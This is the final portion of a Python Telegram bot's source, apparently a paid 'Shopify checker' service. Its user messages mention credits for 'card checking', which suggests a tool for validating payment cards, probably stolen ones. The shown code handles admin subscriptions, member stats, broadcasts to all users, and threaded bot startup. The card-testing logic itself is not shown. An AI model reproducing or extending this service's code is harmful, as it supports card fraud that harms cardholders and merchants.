@safe_handler
def remove_subscription_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/removesub user_id</code>\n\nExample:\n<code>/removesub 5621614605</code>"))
            return
        target_id = int(parts[1])
        sub = get_user_subscription(target_id)
        if not sub:
            tele_bot.reply_to(message, premium_emoji(f"❌ User <code>{target_id}</code> has no active subscription."))
            return
        success = remove_subscription(target_id)
        if not success:
            tele_bot.reply_to(message, premium_emoji("❌ Failed to remove subscription!"))
            return
        tele_bot.reply_to(message, premium_emoji(f"""✅ <b>Subscription Removed!</b>

👤 User: <code>{target_id}</code>
📌 Plan: {sub['plan_name']}

🔓 User no longer has unlimited access."""))
        try:
            tele_bot.send_message(target_id, premium_emoji(f"""⚠️ <b>Subscription Removed!</b>

Your {sub['plan_name']} has been removed.

💳 You will now use credits for card checking.
📊 Use /credits to check your balance."""))
        except:
            pass
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid user ID!"))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['listsubs'])
@safe_handler
def list_subscriptions_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    subs = load_subscriptions()
    if not subs:
        tele_bot.reply_to(message, premium_emoji("📭 No active subscriptions found."))
        return
    text = "📋 <b>Active Subscriptions</b>\n\n"
    text += f"📊 Total: <code>{len(subs)}</code>\n\n"
    for uid, data in subs.items():
        expiry = datetime.fromisoformat(data['expiry'])
        days_left = (expiry - datetime.now()).days
        text += f"""👤 <code>{uid}</code>
├ 📌 {data['plan_name']}
├ ⏱️ {days_left} day(s) left
└ 📅 {expiry.strftime('%Y-%m-%d')}
━━━━━━━━━━━━━━━━━━━━━\n"""
    if len(text) > 4000:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"subscriptions_{timestamp}.txt"
        with open(filename, 'w', encoding='utf-8') as f:
            f.write("ACTIVE SUBSCRIPTIONS\n")
            f.write("=" * 40 + "\n\n")
            for uid, data in subs.items():
                expiry = datetime.fromisoformat(data['expiry'])
                days_left = (expiry - datetime.now()).days
                f.write(f"User: {uid}\n")
                f.write(f"Plan: {data['plan_name']}\n")
                f.write(f"Days Left: {days_left}\n")
                f.write(f"Expiry: {expiry.strftime('%Y-%m-%d %H:%M')}\n")
                f.write("-" * 30 + "\n")
        with open(filename, 'rb') as f:
            tele_bot.send_document(message.chat.id, f, caption=premium_emoji(f"📋 Active Subscriptions\nTotal: {len(subs)}"))
        try:
            os.remove(filename)
        except:
            pass
    else:
        tele_bot.reply_to(message, premium_emoji(text))

@tele_bot.message_handler(commands=['video'])
@safe_handler
def video_command(message):
    user_id = message.from_user.id
    video_text = """🎬 <b>Watch This Video</b>

📹 Check out this amazing content!

💡 Use /start to see the welcome video again."""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("🔄 Play Again", callback_data="play_video"))
    keyboard.add(types.InlineKeyboardButton("🔙 Back", callback_data="main_menu"))
    send_video_with_keyboard(message.chat.id, caption=premium_emoji(video_text), keyboard=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data == "play_video")
def play_video_callback(call):
    video_text = """🎬 <b>Playing Video</b>

📹 Enjoy the content!

💡 Use /start to see the welcome video again."""
    keyboard = types.InlineKeyboardMarkup()
    keyboard.add(types.InlineKeyboardButton("🔄 Play Again", callback_data="play_video"))
    keyboard.add(types.InlineKeyboardButton("🔙 Back", callback_data="main_menu"))
    try:
        tele_bot.delete_message(call.message.chat.id, call.message.message_id)
    except:
        pass
    send_video_with_keyboard(call.message.chat.id, caption=premium_emoji(video_text), keyboard=keyboard)
    safe_answer_callback(call, "🎬 Playing video...")

@tele_bot.message_handler(commands=['setvideo'])
@safe_handler
def set_video_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    if not message.reply_to_message or not message.reply_to_message.video:
        tele_bot.reply_to(message, premium_emoji("""📝 <b>How to set a video:</b>

1️⃣ Reply to a video message
2️⃣ Send <code>/setvideo</code>

📹 The video will be saved as the welcome video.

💡 <b>Note:</b> The video must be from Telegram."""))
        return
    try:
        video = message.reply_to_message.video
        file_id = video.file_id
        global WELCOME_VIDEO_FILE_ID
        WELCOME_VIDEO_FILE_ID = file_id
        with open(VIDEO_CONFIG_FILE, "w", encoding='utf-8') as f:
            json.dump({
                "file_id": file_id,
                "set_by": user_id,
                "set_at": datetime.now().isoformat()
            }, f)
        tele_bot.reply_to(message, premium_emoji(f"""✅ <b>Video Set Successfully!</b>

📹 File ID: <code>{file_id[:30]}...</code>
📊 Duration: {video.duration}s
📐 Width: {video.width}px
📏 Height: {video.height}px

💡 Use <code>/start</code> to see the new video!"""))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['members'])
@safe_handler
def members_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    members = load_members()
    total = len(members)
    if total == 0:
        tele_bot.reply_to(message, premium_emoji("📭 No registered members yet."))
        return
    today = datetime.now().date()
    today_active = 0
    for uid, data in members.items():
        try:
            last_active = datetime.fromisoformat(data.get("last_active", data.get("join_date", "")))
            if last_active.date() == today:
                today_active += 1
        except:
            pass
    sorted_members = sorted(members.items(), key=lambda x: x[1].get('join_date', ''), reverse=True)[:10]
    text = f"""👥 <b>Members Statistics</b>

📊 <b>Total Members:</b> <code>{total}</code>
🟢 <b>Active Today:</b> <code>{today_active}</code>

📋 <b>Recent Members (Last 10):</b>
"""
    for uid, data in sorted_members:
        username = data.get('username', 'N/A')
        first_name = data.get('first_name', 'N/A')[:15]
        join_date = data.get('join_date', 'N/A')[:10]
        text += f"├ <code>{uid}</code> | @{username} | {join_date}\n"
    text += f"\n💡 Use <code>/broadcast</code> to send message to all members."
    tele_bot.reply_to(message, premium_emoji(text))

@tele_bot.message_handler(commands=['broadcast'])
@safe_handler
def broadcast_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        broadcast_text = message.text.split(' ', 1)[1].strip()
        if not broadcast_text:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/broadcast Your message here</code>"))
            return
        members = load_members()
        if not members:
            tele_bot.reply_to(message, premium_emoji("❌ No registered members found!"))
            return
        member_ids = list(members.keys())
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Sending broadcast to <code>{len(member_ids)}</code> members...\n\n⏱️ This may take a few minutes."))
        threading.Thread(target=send_broadcast, args=(member_ids, broadcast_text, user_id, status_msg.message_id, message.chat.id)).start()
    except IndexError:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/broadcast Your message here</code>"))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

def send_broadcast(member_ids, text, admin_id, status_msg_id, chat_id):
    success = 0
    failed = 0
    blocked = 0
    total = len(member_ids)
    for i, member_id in enumerate(member_ids, 1):
        try:
            tele_bot.send_message(int(member_id), premium_emoji(f"""📢 <b>Broadcast Message</b>

{text}

━━━━━━━━━━━━━━━
💡 <i>You received message.</i>"""))
            success += 1
        except Exception as e:
            error_msg = str(e).lower()
            if "user is deactivated" in error_msg or "bot was blocked" in error_msg or "user not found" in error_msg:
                blocked += 1
                remove_member_by_id(member_id)
            else:
                failed += 1
        if i % 5 == 0 or i == total:
            try:
                safe_edit_or_send(chat_id, status_msg_id, premium_emoji(f"""🔄 <b>Sending Broadcast...</b>

📊 <b>Progress:</b> <code>{i}/{total}</code>
✅ <b>Sent:</b> <code>{success}</code>
❌ <b>Failed:</b> <code>{failed}</code>
🚫 <b>Blocked:</b> <code>{blocked}</code>

⏱️ Please wait..."""))
            except:
                pass
        time.sleep(0.05)
    final_report = f"""✅ <b>Broadcast Complete!</b>

📊 <b>Results:</b>
├ ✅ Sent: <code>{success}</code>
├ ❌ Failed: <code>{failed}</code>
├ 🚫 Blocked (Removed): <code>{blocked}</code>
└ 📊 Total Members: <code>{total}</code>

📅 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
💡 Made By @im_porto"""
    try:
        safe_edit_or_send(chat_id, status_msg_id, premium_emoji(final_report))
    except:
        tele_bot.send_message(chat_id, premium_emoji(final_report))

def remove_member_by_id(user_id):
    try:
        members = load_members()
        user_id_str = str(user_id)
        if user_id_str in members:
            del members[user_id_str]
            save_members(members)
            return True
    except:
        pass
    return False

async def shutdown():
    await close_session()
    print("👋 Bot shutdown complete")

def signal_handler(sig, frame):
    print("\n🛑 Shutting down gracefully...")
    loop.run_until_complete(shutdown())
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)
signal.signal(signal.SIGTERM, signal_handler)


# ============ تشغيل Pyrogram في Thread منفصل ============
# ============ تشغيل Telebot في Thread منفصل ============
def run_telebot():
    try:
        print("🤖 Telebot started in separate thread")
        tele_bot.infinity_polling(timeout=30, long_polling_timeout=10)
    except Exception as e:
        print(f"⚠️ Telebot error: {e}")

# ============ تشغيل Pyrogram في Thread منفصل ============
def run_pyrogram():
    try:
        # ✅ إنشاء Event Loop جديد لكل Thread
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        
        print("🚀 Pyrogram running...")
        loop.run_until_complete(pyro_app.start())
        loop.run_forever()
    except Exception as e:
        print(f"⚠️ Pyrogram error: {e}")
    finally:
        try:
            loop.close()
        except:
            pass

# ============ الـ Main ============
if __name__ == "__main__":
    try:
        print("=" * 50)
        print("🚀 STARTING ULTIMATE SHOPIFY CHECKER BOT")
        print("📦 Telebot (Thread) + Pyrogram (Thread)")
        print("=" * 50)
        
        preload_all_data()
        threading.Thread(target=refresh_cached_data, daemon=True).start()
        
        # تشغيل Telebot في Thread
        telebot_thread = threading.Thread(target=run_telebot, daemon=True)
        telebot_thread.start()
        
        # تشغيل Pyrogram في Thread
        pyro_thread = threading.Thread(target=run_pyrogram, daemon=True)
        pyro_thread.start()
        
        # ✅ خلي الـ Main Thread يعيش
        print("✅ Both bots running... Press Ctrl+C to stop")
        while True:
            time.sleep(1)
        
    except KeyboardInterrupt:
        print("\n👋 Bot stopped by user")
    except Exception as e:
        log_error(e, "main_crash")
        print(f"❌ Fatal error: {e}")
        print("🔄 Restarting in 5 seconds...")
        time.sleep(5)
        os.execv(sys.executable, ['python'] + sys.argv)